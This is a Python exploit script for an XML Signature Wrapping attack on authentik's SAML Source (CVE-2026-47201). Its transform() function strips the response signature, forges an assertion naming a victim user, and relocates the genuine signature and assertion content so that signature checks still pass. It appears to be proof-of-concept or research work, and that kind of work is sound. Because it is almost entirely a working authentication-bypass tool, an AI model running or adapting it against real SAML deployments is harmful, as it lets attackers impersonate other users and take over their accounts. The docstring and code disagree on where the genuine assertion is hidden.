"""XSW reconstruction (**) for authentik SAML Source CVE-2026-47201 (verbatim string surgery; exclusive-c14n
makes the relocated genuine assertion digest unchanged).

authentik 2026.2.3 _verify_assertion_signature: xpath /Response/Assertion/Signature (must be exactly one),
verifies it, then consumes signature_nodes[0].getparent() as the assertion.

Attack shape (variant 'nest', the one that defeats this logic):
 - Response signature removed (SP has signed_response=False).
 - The single /Response/Assertion is a FORGED assertion (new ID, NameID=victim).
 - The genuine, valid <Signature> (Reference URI=#<genuine-id>) is placed as the forged assertion's child, so it
   is the one and only /Response/Assertion/Signature and its parent is the forged assertion -> _assertion=forged.
 - The genuine assertion content (its own Signature stripped) is stashed inside that Signature's <ds:Object> with
   its original ID, so xmlsec resolves #<genuine-id> and the digest still verifies.
Other variants kept for the record: 1 forged-before-genuine, 2 forged-after-genuine (both defeated by this code)."""
import os,re,uuid
def transform(xml,victim):
    variant=os.environ.get('XSW_VARIANT','nest')
    x=xml
    a_start=re.search(r'<\w+:Assertion\b',x).start()
    a_end=x.index('</saml:Assertion>')+len('</saml:Assertion>')
    genuine=x[a_start:a_end]
    # remove response-level signature (first <dsig:Signature> before the assertion)
    for m in re.finditer(r'<dsig:Signature\b',x):
        if m.start()<a_start:
            s=m.start(); e=x.index('</dsig:Signature>',s)+len('</dsig:Signature>')
            x=x[:s]+x[e:]
            a_start=re.search(r'<\w+:Assertion\b',x).start()
            a_end=x.index('</saml:Assertion>')+len('</saml:Assertion>')
            genuine=x[a_start:a_end]
            break
    # genuine assertion's own signature
    gsi=genuine.index('<dsig:Signature'); gse=genuine.index('</dsig:Signature>')+len('</dsig:Signature>')
    genuine_sig=genuine[gsi:gse]
    genuine_nosig=genuine[:gsi]+genuine[gse:]
    genuine_id=re.search(r'<\w+:Assertion\b[^>]*\bID="([^"]+)"',genuine).group(1)
    if variant in ('1','2'):
        forged=genuine[:gsi]+genuine[gse:]
        forged=re.sub(r'(<\w+:Assertion\b[^>]*\bID=")[^"]+(")',r'\1_forged_'+uuid.uuid4().hex+r'\2',forged,count=1)
        forged=re.sub(r'(<saml:NameID[^>]*>)[^<]*(</saml:NameID>)',r'\g<1>'+victim+r'\g<2>',forged,count=1)
        forged=forged.replace('>attacker<','>'+victim+'<').replace('attacker@example.test',victim+'@example.test')
        x = x[:a_start]+(forged+genuine if variant=='1' else genuine+forged)+x[a_end:]
        return x
    # variant 'nest': forged assertion keeps the valid (relocated) signature as a direct child; the genuine
    # content (its own signature stripped) is stashed in a <saml:Advice> sibling so (a) xmlsec resolves
    # #genuine-id and the exclusive-c14n digest is unchanged, (b) the enveloped-signature transform does not
    # strip it (the Signature is not its ancestor), (c) /Response/Assertion/Signature stays length 1.
    forged = genuine[:gsi] + genuine_sig + genuine[gse:]         # keep genuine's own signature node (valid)
    forged = re.sub(r'(<\w+:Assertion\b[^>]*\bID=")[^"]+(")',r'\1_forged_'+uuid.uuid4().hex+r'\2',forged,count=1)
    cut = forged.index('</dsig:Signature>')+len('</dsig:Signature>')
    head, tail = forged[:cut], forged[cut:]
    tail = re.sub(r'(<saml:NameID[^>]*>)[^<]*(</saml:NameID>)',r'\g<1>'+victim+r'\g<2>',tail,count=1)
    tail = tail.replace('>attacker<','>'+victim+'<').replace('attacker@example.test',victim+'@example.test')
    # inject the genuine content in an Advice just before </saml:Assertion>
    advice = '<saml:Advice>'+genuine_nosig+'</saml:Advice>'
    tail = tail[:tail.rindex('</saml:Assertion>')] + advice + '</saml:Assertion>'
    forged = head+tail
    x = x[:a_start]+forged+x[a_end:]
    return x
